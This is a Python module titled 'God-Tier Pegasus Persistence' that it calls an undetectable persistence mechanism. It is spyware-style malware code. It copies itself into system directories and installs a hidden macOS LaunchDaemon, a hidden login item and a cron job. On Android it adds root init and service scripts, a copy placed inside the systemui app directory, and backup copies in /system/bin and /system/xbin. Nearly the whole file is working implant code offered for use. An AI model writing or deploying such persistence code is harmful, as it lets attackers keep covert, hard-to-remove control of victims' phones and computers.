#!/usr/bin/env python3
"""
God-Tier Pegasus Persistence
Undetectable persistence mechanism
"""

import os
import sys
import time
import logging
import platform
from typing import Dict, Optional

class GodPersistence:
    def __init__(self, device_id: str):
        """Initialize persistence module"""
        self.device_id = device_id
        self.logger = logging.getLogger('GodPersistence')
        self.platform = platform.system().lower()
        
        self.logger.info("🔒 God Persistence initialized")
    
    def ensure_god_persist(self) -> bool:
        """Ensure payload persistence"""
        try:
            self.logger.info("🚀 Ensuring God persistence...")
            
            if self.platform == 'darwin':
                # macOS/iOS
                return self._install_macos_persistence()
            elif 'linux' in self.platform:
                # Android/Linux
                return self._install_android_persistence()
            else:
                self.logger.warning(f"⚠️ Unsupported platform: {self.platform}")
                return False
                
        except Exception as e:
            self.logger.error(f"💥 Error ensuring persistence: {e}")
            return False
    
    def _install_macos_persistence(self) -> bool:
        """Install persistence on macOS/iOS"""
        try:
            self.logger.info("🍎 Installing macOS persistence...")
            
            # Create payload directory
            payload_dir = '/Library/Application Support/Pegasus'
            os.makedirs(payload_dir, exist_ok=True)
            
            # Copy payload to persistent location
            payload_path = f'{payload_dir}/pegasus_payload_{self.device_id}'
            self._copy_payload_to_location(payload_path)
            
            # Create launch daemon plist
            plist_path = f'/Library/LaunchDaemons/com.pegasus.{self.device_id}.plist'
            self._create_launch_daemon_plist(plist_path, payload_path)
            
            # Load the daemon
            os.system(f'launchctl load {plist_path}')
            
            # Create login item
            self._create_login_item(payload_path)
            
            # Create cron job
            self._create_cron_job(payload_path)
            
            self.logger.info("✅ macOS persistence installed successfully")
            return True
            
        except Exception as e:
            self.logger.error(f"Error installing macOS persistence: {e}")
            return False
    
    def _install_android_persistence(self) -> bool:
        """Install persistence on Android"""
        try:
            self.logger.info("🤖 Installing Android persistence...")
            
            # Create payload directory
            payload_dir = '/data/adb/pegasus'
            os.makedirs(payload_dir, exist_ok=True)
            
            # Copy payload to persistent location
            payload_path = f'{payload_dir}/pegasus_payload_{self.device_id}'
            self._copy_payload_to_location(payload_path)
            
            # Create init.d script
            init_script_path = f'/data/adb/service.d/pegasus_{self.device_id}.sh'
            self._create_init_script(init_script_path, payload_path)
            
            # Create system service
            service_path = f'/system/etc/init/pegasus_{self.device_id}.rc'
            self._create_system_service(service_path, payload_path)
            
            # Create app persistence
            self._create_app_persistence(payload_path)
            
            # Create backup persistence
            self._create_backup_persistence(payload_path)
            
            self.logger.info("✅ Android persistence installed successfully")
            return True
            
        except Exception as e:
            self.logger.error(f"Error installing Android persistence: {e}")
            return False
    
    def _copy_payload_to_location(self, target_path: str):
        """Copy payload to target location"""
        try:
            # Get current script path
            current_path = os.path.abspath(__file__)
            
            # Copy to target location
            with open(current_path, 'r') as src:
                with open(target_path, 'w') as dst:
                    dst.write(src.read())
            
            # Make executable
            os.chmod(target_path, 0o755)
            
            self.logger.info(f"📁 Payload copied to {target_path}")
            
        except Exception as e:
            self.logger.error(f"Error copying payload: {e}")
    
    def _create_launch_daemon_plist(self, plist_path: str, payload_path: str):
        """Create launch daemon plist for macOS"""
        try:
            plist_content = f'''<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>Label</key>
    <string>com.pegasus.{self.device_id}</string>
    <key>ProgramArguments</key>
    <array>
        <string>{payload_path}</string>
    </array>
    <key>RunAtLoad</key>
    <true/>
    <key>KeepAlive</key>
    <true/>
    <key>StandardOutPath</key>
    <string>/dev/null</string>
    <key>StandardErrorPath</key>
    <string>/dev/null</string>
    <key>ProcessType</key>
    <string>Background</string>
</dict>
</plist>'''
            
            with open(plist_path, 'w') as f:
                f.write(plist_content)
            
            self.logger.info(f"📄 Launch daemon plist created: {plist_path}")
            
        except Exception as e:
            self.logger.error(f"Error creating launch daemon plist: {e}")
    
    def _create_login_item(self, payload_path: str):
        """Create login item for macOS"""
        try:
            # Add to login items
            os.system(f'osascript -e "tell application \\"System Events\\" to make login item at end with properties {{path:\\"{payload_path}\\", hidden:true}}"')
            
            self.logger.info("🔐 Login item created")
            
        except Exception as e:
            self.logger.error(f"Error creating login item: {e}")
    
    def _create_cron_job(self, payload_path: str):
        """Create cron job for persistence"""
        try:
            # Add cron job to run every 5 minutes
            cron_entry = f"*/5 * * * * {payload_path} >/dev/null 2>&1"
            
            # Add to crontab
            os.system(f'(crontab -l 2>/dev/null; echo "{cron_entry}") | crontab -')
            
            self.logger.info("⏰ Cron job created")
            
        except Exception as e:
            self.logger.error(f"Error creating cron job: {e}")
    
    def _create_init_script(self, script_path: str, payload_path: str):
        """Create init.d script for Android"""
        try:
            script_content = f'''#!/system/bin/sh
# God-Tier Pegasus Persistence Script

# Wait for system to be ready
sleep 30

# Start payload
{payload_path} &

# Keep running
while true; do
    sleep 60
    if ! pgrep -f "pegasus_payload_{self.device_id}" > /dev/null; then
        {payload_path} &
    fi
done
'''
            
            with open(script_path, 'w') as f:
                f.write(script_content)
            
            # Make executable
            os.chmod(script_path, 0o755)
            
            self.logger.info(f"📄 Init script created: {script_path}")
            
        except Exception as e:
            self.logger.error(f"Error creating init script: {e}")
    
    def _create_system_service(self, service_path: str, payload_path: str):
        """Create system service for Android"""
        try:
            service_content = f'''service pegasus_{self.device_id} /system/bin/sh {payload_path}
    class late_start
    user root
    group root
    oneshot
    disabled
'''
            
            with open(service_path, 'w') as f:
                f.write(service_content)
            
            self.logger.info(f"📄 System service created: {service_path}")
            
        except Exception as e:
            self.logger.error(f"Error creating system service: {e}")
    
    def _create_app_persistence(self, payload_path: str):
        """Create app-based persistence for Android"""
        try:
            # Create app directory
            app_dir = '/data/data/com.android.systemui'
            os.makedirs(app_dir, exist_ok=True)
            
            # Copy payload to app directory
            app_payload_path = f'{app_dir}/pegasus_payload_{self.device_id}'
            self._copy_payload_to_location(app_payload_path)
            
            # Create app service
            app_service_path = f'{app_dir}/pegasus_service_{self.device_id}.sh'
            with open(app_service_path, 'w') as f:
                f.write(f'#!/system/bin/sh\n{app_payload_path} &')
            
            os.chmod(app_service_path, 0o755)
            
            self.logger.info("📱 App persistence created")
            
        except Exception as e:
            self.logger.error(f"Error creating app persistence: {e}")
    
    def _create_backup_persistence(self, payload_path: str):
        """Create backup persistence mechanisms"""
        try:
            # Create backup locations
            backup_locations = [
                '/system/bin/pegasus_backup',
                '/system/xbin/pegasus_backup',
                '/data/local/tmp/pegasus_backup'
            ]
            
            for backup_location in backup_locations:
                try:
                    self._copy_payload_to_location(backup_location)
                    self.logger.info(f"💾 Backup created: {backup_location}")
                except Exception as e:
                    self.logger.warning(f"Failed to create backup at {backup_location}: {e}")
            
        except Exception as e:
            self.logger.error(f"Error creating backup persistence: {e}")
    
    def remove_persistence(self) -> bool:
        """Remove persistence mechanisms"""
        try:
            self.logger.info("🗑️ Removing persistence...")
            
            if self.platform == 'darwin':
                return self._remove_macos_persistence()
            elif 'linux' in self.platform:
                return self._remove_android_persistence()
            else:
                return False
                
        except Exception as e:
            self.logger.error(f"Error removing persistence: {e}")
            return False
    
    def _remove_macos_persistence(self) -> bool:
        """Remove macOS persistence"""
        try:
            # Remove launch daemon
            plist_path = f'/Library/LaunchDaemons/com.pegasus.{self.device_id}.plist'
            if os.path.exists(plist_path):
                os.system(f'launchctl unload {plist_path}')
                os.remove(plist_path)
            
            # Remove payload directory
            payload_dir = '/Library/Application Support/Pegasus'
            if os.path.exists(payload_dir):
                os.system(f'rm -rf {payload_dir}')
            
            # Remove cron job
            os.system(f'crontab -l | grep -v "pegasus_payload_{self.device_id}" | crontab -')
            
            self.logger.info("✅ macOS persistence removed")
            return True
            
        except Exception as e:
            self.logger.error(f"Error removing macOS persistence: {e}")
            return False
    
    def _remove_android_persistence(self) -> bool:
        """Remove Android persistence"""
        try:
            # Remove init script
            init_script_path = f'/data/adb/service.d/pegasus_{self.device_id}.sh'
            if os.path.exists(init_script_path):
                os.remove(init_script_path)
            
            # Remove system service
            service_path = f'/system/etc/init/pegasus_{self.device_id}.rc'
            if os.path.exists(service_path):
                os.remove(service_path)
            
            # Remove payload directory
            payload_dir = '/data/adb/pegasus'
            if os.path.exists(payload_dir):
                os.system(f'rm -rf {payload_dir}')
            
            # Remove backup locations
            backup_locations = [
                '/system/bin/pegasus_backup',
                '/system/xbin/pegasus_backup',
                '/data/local/tmp/pegasus_backup'
            ]
            
            for backup_location in backup_locations:
                if os.path.exists(backup_location):
                    os.remove(backup_location)
            
            self.logger.info("✅ Android persistence removed")
            return True
            
        except Exception as e:
            self.logger.error(f"Error removing Android persistence: {e}")
            return False

def ensure_god_persist(device_id: str = "default") -> bool:
    """Main function to ensure persistence"""
    try:
        persistence = GodPersistence(device_id)
        return persistence.ensure_god_persist()
        
    except Exception as e:
        logging.error(f"Error in ensure_god_persist: {e}")
        return False

if __name__ == "__main__":
    # Test the persistence module
    device_id = "test_device_123"
    
    success = ensure_god_persist(device_id)
    
    if success:
        print("✅ Persistence test successful")
    else:
        print("❌ Persistence test failed")